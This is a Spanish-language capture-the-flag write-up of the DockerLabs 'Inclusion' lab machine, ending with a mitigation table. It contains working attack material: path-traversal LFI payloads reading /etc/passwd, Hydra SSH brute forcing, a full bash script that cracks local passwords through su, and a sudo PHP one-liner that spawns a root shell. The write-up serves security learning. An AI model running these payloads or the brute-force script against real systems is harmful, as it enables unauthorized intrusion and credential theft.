# Inclusion — DockerLabs Writeup

**Platform:** DockerLabs | **Difficulty:** mid | **Target IP:** 172.17.0.2

## Descripcion

Vulnerabilidad local file inclusion (LFI) y fuerza bruta contra el protocolo SSH después de haber explotado el LFI.

## Attack chain

**Nmap → Web Enumeration (Gobuster) → Local File Inclusion (LFI) → SSH Brute Force → User Pivot (manchi → seller) → Sudo Abuse (PHP) → Root**

## 1. Reconocimiento

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/inclusion]
└─$ nmap -sC -sV -p- 172.17.0.2    
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 11:32 -0300
Nmap scan report for www.cinema.dl (172.17.0.2)
Host is up (0.0000070s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey: 
|   256 03:cf:72:54:de:54:ae:cd:2a:16:58:6b:8a:f5:52:dc (ECDSA)
|_  256 13:bb:c2:12:f5:97:30:a1:49:c7:f9:d0:ba:d0:5e:f7 (ED25519)
80/tcp open  http    Apache httpd 2.4.57 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.57 (Debian)
MAC Address: 66:E9:00:01:AE:98 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.77 seconds
```

Solo dos puertos abiertos: SSH y HTTP. El puerto 80 muestra la página default de Apache ("It works"), así que toca fuzzear directorios.

![pagina](./images/apache.png)

## 2. Enumeración web

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/inclusion]
└─$ gobuster dir -u http://172.17.0.2/ -w /usr/share/wordlists/dirb/common.txt -x php               
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.17.0.2/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess.php        (Status: 403) [Size: 275]
.htpasswd            (Status: 403) [Size: 275]
.hta.php             (Status: 403) [Size: 275]
.hta                 (Status: 403) [Size: 275]
.htaccess            (Status: 403) [Size: 275]
.htpasswd.php        (Status: 403) [Size: 275]
index.html           (Status: 200) [Size: 10701]
server-status        (Status: 403) [Size: 275]
shop                 (Status: 301) [Size: 307] [--> http://172.17.0.2/shop/]
Progress: 9226 / 9226 (100.00%)
===============================================================
Finished
===============================================================
```

![shop](./images/shop.png)

Encuentra el directorio `/shop/`. Fuzzeo adentro para ver si hay más archivos:

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/inclusion]
└─$ gobuster dir -u http://172.17.0.2/shop/ -w /usr/share/wordlists/dirb/common.txt -x php
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.17.0.2/shop/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 275]
.htpasswd.php        (Status: 403) [Size: 275]
.htpasswd            (Status: 403) [Size: 275]
.htaccess            (Status: 403) [Size: 275]
.htaccess.php        (Status: 403) [Size: 275]
.hta.php             (Status: 403) [Size: 275]
index.php            (Status: 200) [Size: 1112]
Progress: 9226 / 9226 (100.00%)
===============================================================
Finished
===============================================================
```

Solo `index.php` ("Tienda de Teclados"), con el mensaje:

```
"Error de Sistema: ($_GET['archivo']");
```

Esto delata el nombre del parámetro vulnerable: `archivo`.

## 3. Explotación del LFI

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/inclusion]
└─$ curl -s "http://172.17.0.2/shop/index.php?archivo=../../../../etc/passwd"
<pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
seller:x:1000:1000:seller,,,:/home/seller:/bin/bash
manchi:x:1001:1001:manchi,,,:/home/manchi:/bin/bash
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:102::/nonexistent:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
</pre>

```
![curl](./images/curl.png)

Confirmado el LFI, con los usuarios `seller` (1000) y `manchi` (1001) como objetivos.

Intenté leer el código fuente vía `php://filter`:

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/inclusion]
└─$ curl -s "http://172.17.0.2/shop/index.php?archivo=php://filter/convert.base64-encode/resource=index.php"
<img src="keyboard.jpg" alt="Teclado" class="imagen-teclado">    </div>
```

Falla: el filtro bloquea cualquier `"://"`, no devuelve ni siquiera el comentario de error. Tampoco existe `/var/log/auth.log` (Debian 12, solo logging vía `journald`), descartando el log poisoning clásico.

Leyendo el propio `index.php` vía traversal plano sí se obtiene el código fuente completo:

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/inclusion]
└─$ curl -s "http://172.17.0.2/shop/index.php?archivo=../../../../var/www/html/shop/index.php"
        <pre>
        <?php
            $ruta_imagen = "keyboard.jpg";

            if(isset($_GET['archivo']) && strpos($_GET['archivo'], '../') !== false) {
                $ruta_base = $_GET['archivo'];

                if(is_readable($ruta_base) && strpos($ruta_base, '../') === 0) {
                    $contenido = file_get_contents($ruta_base);

                    echo "<pre>$contenido</pre>";
                } else {
                    echo "<!-- Error de Sistema: " . htmlspecialchars($_GET["archivo"]) . " -->";
                }
            } else {
                echo '<img src="' . $ruta_imagen . '" alt="Teclado" class="imagen-teclado">';
            }
        ?>
```

El filtro exige que el parámetro **comience literalmente con `../`** (`strpos(...) === 0`); por eso cualquier wrapper tipo `php://` queda descartado desde el vamos.

## 4. Fuerza bruta (SSH remota + local)

Primero, fuerza bruta remota por SSH contra `manchi`:

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/inclusion]
└─$ hydra -l manchi -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -t 4
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-10 19:24:46
[DATA] max 4 tasks per 1 server, overall 4 tasks, 14344399 login tries (l:1/p:14344399), ~3586100 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: manchi   password: lovely
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-10 19:25:08

```

Con shell de `manchi`, enumeración de privesc sin resultados (sin sudo, sin SUID raros). Se confirma que root no acepta login por contraseña vía SSH:

```
manchi@d4dee273f884:~$ grep -i permitrootlogin /etc/ssh/sshd_config
#PermitRootLogin prohibit-password
```

Siendo `prohibit-password` el default de OpenSSH, esto cierra cualquier intento de fuerza bruta contra `root` por SSH, con o sin herramientas instaladas.

Para `seller`, sin `sshpass` disponible en el target, se armó un script de fuerza bruta **local** usando `su` + PAM:

```
manchi@2ca2165877fb:/tmp$ cat bruteforce.sh 
#!/bin/bash

if [ "$#" -ne 2 ]; then
    echo "Uso: ./bruteforce.sh <usuario> <wordlist>"
    exit 1
fi

usuario="$1"
wordlist="$2"

while IFS= read -r clave; do
    echo "Probando: $clave"
    echo "$clave" | su "$usuario" -c 'echo OK' &>/dev/null

    if [ "$?" -eq 0 ]; then
        echo "¡Encontrada! Usuario: $usuario / Clave: $clave"
        exit 0
    fi
done < "$wordlist"

echo "No se encontró la clave en el diccionario."
```

**Lógica del script:** `su` autentica contra PAM usando `/etc/shadow`. En este entorno containerizado, al no haber una tty real controlando el proceso, PAM cae a leer la contraseña desde stdin en vez de pedirla interactivamente, lo que permite inyectarla por pipe. Si la autenticación es correcta, el comando `-c 'echo OK'` se ejecuta y el exit code (`$?`) es `0`; si falla, `su` nunca llega a ejecutarlo y el exit code es distinto de cero.

```
manchi@2ca2165877fb:/tmp$ ./bruteforce.sh seller /tmp/small.txt
Probando: 123456
Probando: 12345
Probando: 123456789
Probando: password
Probando: iloveyou
Probando: princess
Probando: 1234567
Probando: rockyou
Probando: 12345678
Probando: abc123
Probando: nicole
Probando: daniel
Probando: babygirl
Probando: monkey
Probando: lovely
Probando: jessica
Probando: 654321
Probando: michael
Probando: ashley
Probando: qwerty
¡Encontrada! Usuario: seller / Clave: qwerty
```

## 5. Escalada de privilegios

```
seller@2ca2165877fb:/tmp$ sudo -l
Matching Defaults entries for seller on 2ca2165877fb:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User seller may run the following commands on 2ca2165877fb:
    (ALL) NOPASSWD: /usr/bin/php
```

Binario clásico de GTFOBins. Escalada directa a root:

```
seller@2ca2165877fb:/tmp$ sudo php -r "system('/bin/bash');"
root@2ca2165877fb:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
root@2ca2165877fb:/tmp# whoami
root
```
# Conclusión

A partir del escaneo inicial con **Nmap**, se identificaron dos servicios expuestos: SSH en el puerto `22` y Apache en el puerto `80`. Mediante **Gobuster** se descubrió el directorio `/shop/`, donde un parámetro vulnerable permitió explotar una **Local File Inclusion (LFI)**, obteniendo acceso al código fuente y a archivos sensibles del sistema. Posteriormente, mediante fuerza bruta contra SSH, se consiguió acceso como `manchi`, y utilizando `su` junto con un diccionario se obtuvieron las credenciales del usuario `seller`.

La enumeración de permisos sudo reveló que `seller` podía ejecutar **PHP como root sin contraseña**. Aprovechando esta configuración incorrecta y mediante la ejecución de comandos desde PHP, se consiguió una shell privilegiada, completando la escalada hasta root.

En conclusión, esta máquina combina una vulnerabilidad de **LFI** que permite acceder a información sensible con técnicas de fuerza bruta y una escalada de privilegios basada en permisos sudo mal configurados, demostrando cómo la exposición de archivos internos y las configuraciones inseguras pueden comprometer completamente un sistema.

| Vulnerabilidad / Técnica | Impacto | Mitigación |
|---|---|---|
| **Local File Inclusion (LFI)** | Permite leer archivos sensibles del sistema y exponer código fuente, usuarios e información útil para comprometer el servicio. | Validar estrictamente las rutas, utilizar listas permitidas de archivos y evitar que parámetros controlados por el usuario determinen rutas de lectura. |
| **Fuerza bruta contra SSH** | Permite obtener acceso remoto mediante credenciales débiles. | Implementar contraseñas robustas, limitar intentos de autenticación y utilizar claves SSH junto con controles de acceso. |
| **Contraseñas débiles en cuentas locales** | Facilita comprometer usuarios mediante ataques de diccionario y reutilización de credenciales. | Aplicar políticas de contraseñas robustas, evitar credenciales predecibles y utilizar mecanismos de autenticación seguros. |
| **Permisos sudo excesivos sobre PHP** | Permite ejecutar comandos arbitrarios con privilegios de root y obtener control completo del sistema. | Restringir permisos sudo a comandos estrictamente necesarios y evitar conceder ejecución privilegiada a intérpretes como PHP. |

## Recomendaciones generales

- Validar y sanitizar correctamente los parámetros utilizados para acceder a archivos.
- Evitar la exposición de código fuente y archivos sensibles mediante vulnerabilidades de inclusión.
- Implementar políticas de contraseñas robustas y mecanismos de protección contra fuerza bruta.
- Auditar periódicamente las configuraciones SSH y los permisos sudo de los usuarios.
- Aplicar el principio de mínimo privilegio en servicios, cuentas y binarios ejecutables.





